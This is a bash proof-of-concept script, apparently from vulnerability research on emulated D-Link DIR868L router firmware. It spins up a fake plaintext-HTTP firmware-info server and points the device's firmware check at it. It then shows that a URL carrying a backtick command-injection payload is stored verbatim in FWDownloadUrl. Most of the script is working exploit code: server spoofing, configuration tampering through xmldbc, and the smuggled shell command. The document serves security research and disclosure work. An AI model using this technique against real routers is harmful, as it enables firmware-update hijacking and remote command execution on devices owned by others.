#!/bin/bash
# DIR868L-F2 dynamic PoC — part 1: establish the Source.
# Establishes that /runtime/firmware/FWDownloadUrl receives an attacker-controlled
# string taken verbatim from a plaintext-HTTP firmware-info response.
set -u
D=<rehost-dir>
R=$D/rehost/rootfs
PORT=18098
MARK=/tmp/FIND0002_PWNED
rm -f $R$MARK $MARK

PAYLOAD_URL=http://127.0.0.1:$PORT/fw.bin`touch${IFS}/tmp/FIND0002_PWNED`;echo

echo "=== 1. fake firmware-info server on 127.0.0.1:$PORT ==="
cat > /tmp/fake_fw.py <<'PY'
from http.server import BaseHTTPRequestHandler, HTTPServer
import sys
URL = sys.argv[1] if len(sys.argv) > 1 else "http://x/fw.bin"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 18099
# NOTE: checkfw.sh extracts the URL with:
# FWDownloadUrl=`grep Firmware /tmp/fwinfo.xml | sed -r 's/.*<Firmware>//' | sed -r 's/<\/Firmware>.*//'`
# `grep Firmware` is unanchored and case-sensitive, so the FIRST line containing
# the literal "Firmware" must be the <Firmware> element itself (a real device
# returns a compact/one-line document). Put it first and alone on its line.
BODY = ("""<Firmware>%s</Firmware>
<Major>9</Major><Minor>99</Minor><Date>2026-10-17</Date>
""" % URL).encode()
class H(BaseHTTPRequestHandler):
 def do_GET(self):
 self.send_response(200)
 self.send_header("Content-Length", str(len(BODY)))
 self.end_headers(); self.wfile.write(BODY)
 def log_message(self, *a): pass
HTTPServer(("127.0.0.1", PORT), H).serve_forever()
PY
pkill -f '[f]ake_fw.py' 2>/dev/null; sleep 1
nohup python3 /tmp/fake_fw.py "$PAYLOAD_URL" $PORT >/dev/null 2>&1 &
sleep 2
echo "--- server response ---"
curl -s -m 5 http://127.0.0.1:$PORT/ | head -6

echo
echo "=== 2. make the DNS precheck pass (ENVIRONMENT SIMULATION) ==="
echo "resolv.conf is a dangling symlink -> /var/etc/resolv.conf ; create it"
mkdir -p $R/var/etc
printf 'nameserver 127.0.0.1\n' > $R/var/etc/resolv.conf
cat $R/var/etc/resolv.conf
echo "--- inside chroot ---"
chroot $R /bin/sh -c 'grep nameserver /etc/resolv.conf' 2>&1 | head -2

echo
echo "=== 3. point the device firmware-check at the fake server ==="
echo "--- before (vendor default) ---"
chroot $R /usr/sbin/xmldbc -g /runtime/device/fwinfosrv 2>/dev/null; echo
chroot $R /usr/sbin/xmldbc -g /runtime/device/fwinfopath 2>/dev/null; echo
chroot $R /usr/sbin/xmldbc -s /runtime/device/fwinfosrv 127.0.0.1:$PORT 2>&1 | head -1
chroot $R /usr/sbin/xmldbc -s /runtime/device/fwinfopath / 2>&1 | head -1
echo "--- after ---"
chroot $R /usr/sbin/xmldbc -g /runtime/device/fwinfosrv; echo
chroot $R /usr/sbin/xmldbc -g /runtime/device/fwinfopath; echo

echo
echo "=== 4. run checkfw.sh ==="
timeout 150 chroot $R /bin/sh /etc/events/checkfw.sh 2>&1 | tail -10

echo
echo "=== 5. RESULT: did FWDownloadUrl receive the payload? ==="
FW=$(chroot $R /usr/sbin/xmldbc -g /runtime/firmware/FWDownloadUrl 2>/dev/null)
echo "FWDownloadUrl = [$FW]"
if [ "$FW" = "$PAYLOAD_URL" ]; then
 echo ">>> SOURCE ESTABLISHED: plaintext-HTTP response -> xmldbc -> FWDownloadUrl"
else
 echo ">>> NOT established (got: [$FW])"
 echo "--- raw fwinfo.xml ---"; head -12 $R/tmp/fwinfo.xml 2>/dev/null
 echo "--- /runtime/firmware dump ---"; chroot $R /usr/sbin/xmldbc -W /runtime/firmware 2>/dev/null | head -25
fi
echo END
